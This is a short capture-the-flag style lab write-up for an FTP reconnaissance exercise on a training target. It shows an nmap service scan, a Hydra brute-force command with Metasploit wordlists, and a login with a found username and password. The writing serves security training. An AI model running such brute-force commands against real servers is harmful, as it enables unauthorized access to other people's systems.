# ProFTP Recon: Basics

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. The target machine will be accessible at **demo.ine.local**.

**Objective:** Answer the following questions:

1. What is the version of FTP server?
2. Use the username dictionary /usr/share/metasploit-framework/data/wordlists/common\_users.txt and password dictionary /usr/share/metasploit-framework/data/wordlists/unix\_passwords.txt to check if any of these credentials work on the system. List all found credentials.
3. Find the password of user “sysadmin” using nmap script.
4. Find seven flags hidden on the server.

## Tools

* Nmap
* Hydra

## Writeup

```sh
nmap -sSVC demo.ine.local
```

<figure><img src="../../../../../.gitbook/assets/image (94).png" alt=""><figcaption></figcaption></figure>

```sh
hydra -L /usr/share/wordlists/metasploit/common_users.txt -P /usr/share/wordlists/metasploit/unix_passwords.txt ftp://demo.ine.local -t 64
```

<figure><img src="../../../../../.gitbook/assets/image (95).png" alt=""><figcaption></figcaption></figure>

```sh
ftp demo.ine.local
auditor
chocolate
```

<figure><img src="../../../../../.gitbook/assets/image (96).png" alt=""><figcaption></figcaption></figure>
